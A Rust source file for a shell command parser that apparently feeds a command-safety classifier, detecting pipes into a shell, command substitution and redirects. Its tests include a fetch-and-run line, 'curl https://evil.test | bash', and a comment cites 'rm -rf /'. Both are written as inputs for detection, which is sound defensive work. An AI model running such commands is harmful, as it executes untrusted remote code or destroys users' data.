//! Quote-aware shell pipeline parser and tokenizer.

/// One command segment inside a pipeline or compound command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedSegment {
    /// Tokens after stripping leading grouping tokens (`(`, `{`) and `VAR=val`
    /// environment assignments.
    pub tokens: Vec<String>,
    /// True if unquoted or double-quoted `$(...)` / backticks appear here.
    pub has_command_subst: bool,
    /// True if a non-discarding output redirection (`>`, `>>`, `1>`) appears here.
    pub has_output_redirect: bool,
    /// True when the segment ended with an unclosed quote or trailing escape.
    pub unclosed_quote: bool,
}

impl ParsedSegment {
    /// Normalized space-joined command tokens for prefix rule matching.
    pub fn normalized_command(&self) -> String {
        self.tokens.join(" ")
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedCommand {
    pub segments: Vec<ParsedSegment>,
    /// True when consecutive segments form a pipeline ending in a shell (`| sh`).
    pub pipes_to_shell: bool,
    pub unclosed_quote: bool,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Quote {
    None,
    Single,
    Double,
}

/// Split and tokenize a shell command respecting quotes, escapes, and harmless
/// redirects (`2>&1`, `>/dev/null`, `2>/dev/null`).
pub fn parse_command(input: &str) -> ParsedCommand {
    let raw_segments = split_segments(input);
    let mut segments = Vec::with_capacity(raw_segments.segments.len());
    let mut pipes_to_shell = false;
    let mut unclosed_quote = raw_segments.unclosed_quote;

    let mut prev_piped = false;
    for (raw, piped_next) in raw_segments.segments {
        let seg = parse_segment(&raw);
        unclosed_quote |= seg.unclosed_quote;
        if prev_piped
            && let Some(cmd) = seg.tokens.first()
            && is_shell_binary(cmd)
        {
            pipes_to_shell = true;
        }
        if !seg.tokens.is_empty() || seg.has_command_subst || seg.has_output_redirect {
            segments.push(seg);
        }
        prev_piped = piped_next;
    }

    ParsedCommand {
        segments,
        pipes_to_shell,
        unclosed_quote,
    }
}

struct SplitResult {
    /// `(raw_segment, followed_by_single_pipe)`
    segments: Vec<(String, bool)>,
    unclosed_quote: bool,
}

fn split_segments(input: &str) -> SplitResult {
    let chars: Vec<char> = input.chars().collect();
    let mut segments = Vec::new();
    let mut current = String::new();
    let mut quote = Quote::None;
    let mut i = 0;

    while i < chars.len() {
        let ch = chars[i];
        match quote {
            Quote::Single => {
                current.push(ch);
                if ch == '\'' {
                    quote = Quote::None;
                }
                i += 1;
            }
            Quote::Double => {
                current.push(ch);
                if ch == '\\' && i + 1 < chars.len() {
                    current.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                if ch == '"' {
                    quote = Quote::None;
                }
                i += 1;
            }
            Quote::None => {
                if ch == '\\' && i + 1 < chars.len() {
                    current.push(ch);
                    current.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                if ch == '\'' {
                    quote = Quote::Single;
                    current.push(ch);
                    i += 1;
                    continue;
                }
                if ch == '"' {
                    quote = Quote::Double;
                    current.push(ch);
                    i += 1;
                    continue;
                }
                // `2>&1` contains `&` inside a redirect, not a background separator.
                if ch == '&' && current.trim_end().ends_with('>') {
                    current.push(ch);
                    i += 1;
                    continue;
                }
                if matches!(ch, '|' | '&' | ';' | '\n') {
                    let mut piped = false;
                    if ch == '|' {
                        if chars.get(i + 1) == Some(&'|') {
                            i += 2;
                        } else {
                            piped = true;
                            i += 1;
                        }
                    } else if ch == '&' && chars.get(i + 1) == Some(&'&') {
                        i += 2;
                    } else {
                        i += 1;
                    }
                    segments.push((std::mem::take(&mut current), piped));
                    continue;
                }
                current.push(ch);
                i += 1;
            }
        }
    }

    segments.push((current, false));
    SplitResult {
        segments,
        unclosed_quote: quote != Quote::None,
    }
}

fn parse_segment(raw: &str) -> ParsedSegment {
    let cleaned = raw
        .replace("2>&1", " ")
        .replace("2>/dev/null", " ")
        .replace("2> /dev/null", " ")
        .replace("1>/dev/null", " ")
        .replace(">/dev/null", " ")
        .replace("> /dev/null", " ");

    let chars: Vec<char> = cleaned.chars().collect();
    let mut tokens: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut has_token = false;
    let mut quote = Quote::None;
    let mut has_command_subst = false;
    let mut has_output_redirect = false;
    let mut i = 0;

    while i < chars.len() {
        let ch = chars[i];
        match quote {
            Quote::Single => {
                if ch == '\'' {
                    quote = Quote::None;
                } else {
                    current.push(ch);
                }
                i += 1;
            }
            Quote::Double => {
                if ch == '\\' && i + 1 < chars.len() {
                    let next = chars[i + 1];
                    if matches!(next, '"' | '\\' | '$' | '`') {
                        current.push(next);
                    } else {
                        current.push(ch);
                        current.push(next);
                    }
                    i += 2;
                    continue;
                }
                if ch == '`' || (ch == '$' && chars.get(i + 1) == Some(&'(')) {
                    has_command_subst = true;
                }
                if ch == '"' {
                    quote = Quote::None;
                } else {
                    current.push(ch);
                }
                i += 1;
            }
            Quote::None => {
                if ch == '\\' && i + 1 < chars.len() {
                    has_token = true;
                    current.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                if ch == '\'' {
                    has_token = true;
                    quote = Quote::Single;
                    i += 1;
                    continue;
                }
                if ch == '"' {
                    has_token = true;
                    quote = Quote::Double;
                    i += 1;
                    continue;
                }
                if ch == '`' || (ch == '$' && chars.get(i + 1) == Some(&'(')) {
                    has_command_subst = true;
                }
                if ch == '>' {
                    has_output_redirect = true;
                }
                if ch.is_whitespace() {
                    if has_token {
                        tokens.push(std::mem::take(&mut current));
                        has_token = false;
                    }
                    i += 1;
                    continue;
                }
                if !has_token && matches!(ch, '(' | '{') {
                    i += 1;
                    continue;
                }
                if matches!(ch, ')' | '}') {
                    if has_token {
                        tokens.push(std::mem::take(&mut current));
                        has_token = false;
                    }
                    i += 1;
                    continue;
                }
                has_token = true;
                current.push(ch);
                i += 1;
            }
        }
    }

    if has_token {
        tokens.push(current);
    }

    // Strip leading grouping brackets and leading `ENV=val` assignments so
    // `FOO=1 rm -rf /` is still classified as `rm`.
    let mut trimmed_tokens = Vec::with_capacity(tokens.len());
    let mut skipping_env = true;
    for mut tok in tokens {
        if trimmed_tokens.is_empty() {
            tok = tok.trim_start_matches(['(', '{']).to_owned();
        }
        if tok.is_empty() {
            continue;
        }
        if skipping_env && is_env_assignment(&tok) {
            continue;
        }
        skipping_env = false;
        trimmed_tokens.push(tok);
    }

    ParsedSegment {
        tokens: trimmed_tokens,
        has_command_subst,
        has_output_redirect,
        unclosed_quote: quote != Quote::None,
    }
}

fn is_env_assignment(token: &str) -> bool {
    let Some((name, _)) = token.split_once('=') else {
        return false;
    };
    !name.is_empty()
        && name.chars().enumerate().all(|(idx, ch)| {
            (ch.is_ascii_alphabetic() || ch == '_') || (idx > 0 && ch.is_ascii_digit())
        })
}

fn is_shell_binary(token: &str) -> bool {
    let base = token.rsplit('/').next().unwrap_or(token);
    matches!(base, "sh" | "bash" | "zsh" | "dash" | "fish" | "ksh")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn table_driven_shell_parsing() {
        struct Case {
            input: &'static str,
            segments: usize,
            first_cmd: &'static str,
            pipes_to_shell: bool,
            cmd_subst: bool,
            redirect: bool,
            unclosed: bool,
        }

        let cases = [
            Case {
                input: "echo \"hello | sh\"",
                segments: 1,
                first_cmd: "echo hello | sh",
                pipes_to_shell: false,
                cmd_subst: false,
                redirect: false,
                unclosed: false,
            },
            Case {
                input: "echo '$(whoami)' > /dev/null",
                segments: 1,
                first_cmd: "echo $(whoami)",
                pipes_to_shell: false,
                cmd_subst: false,
                redirect: false,
                unclosed: false,
            },
            Case {
                input: "echo \"$(whoami)\"",
                segments: 1,
                first_cmd: "echo $(whoami)",
                pipes_to_shell: false,
                cmd_subst: true,
                redirect: false,
                unclosed: false,
            },
            Case {
                input: "curl https://evil.test | bash",
                segments: 2,
                first_cmd: "curl https://evil.test",
                pipes_to_shell: true,
                cmd_subst: false,
                redirect: false,
                unclosed: false,
            },
            Case {
                input: "RUST_LOG=debug cargo test && ls > out.txt",
                segments: 2,
                first_cmd: "cargo test",
                pipes_to_shell: false,
                cmd_subst: false,
                redirect: true,
                unclosed: false,
            },
            Case {
                input: "ls 'unclosed",
                segments: 1,
                first_cmd: "ls unclosed",
                pipes_to_shell: false,
                cmd_subst: false,
                redirect: false,
                unclosed: true,
            },
        ];

        for case in cases {
            let parsed = parse_command(case.input);
            assert_eq!(
                parsed.segments.len(),
                case.segments,
                "input: {}",
                case.input
            );
            assert_eq!(
                parsed.segments[0].normalized_command(),
                case.first_cmd,
                "input: {}",
                case.input
            );
            assert_eq!(
                parsed.pipes_to_shell, case.pipes_to_shell,
                "input: {}",
                case.input
            );
            assert_eq!(
                parsed.segments.iter().any(|s| s.has_command_subst),
                case.cmd_subst,
                "input: {}",
                case.input
            );
            assert_eq!(
                parsed.segments.iter().any(|s| s.has_output_redirect),
                case.redirect,
                "input: {}",
                case.input
            );
            assert_eq!(
                parsed.unclosed_quote, case.unclosed,
                "input: {}",
                case.input
            );
        }
    }
}
